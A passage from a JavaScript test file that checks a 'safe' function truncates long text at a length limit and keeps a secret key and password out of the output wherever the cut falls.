        // A space before it: the secret is a word of its own, wherever the lead was cut.
        const said = safe(`${lead.slice(0, 7999 - shift)} ${tail}`, 9000)
        expect([shift, tail.slice(0, 8), said.includes(key.slice(0, 12)), said.includes(pw.slice(0, 6))]).toEqual([shift, tail.slice(0, 8), false, false])
      }
    }
  }
  // A text that ends before that place is read whole; one cut between two words loses neither.
  expect(safe(`${'e '.repeat(3998)}end`, 9000).endsWith('e end')).toBe(true)
  expect(safe(`${'e '.repeat(3998)}last next`, 9000).endsWith('e last')).toBe(true)
  expect(safe('x'.repeat(9000), 9000)).toBe('')
})
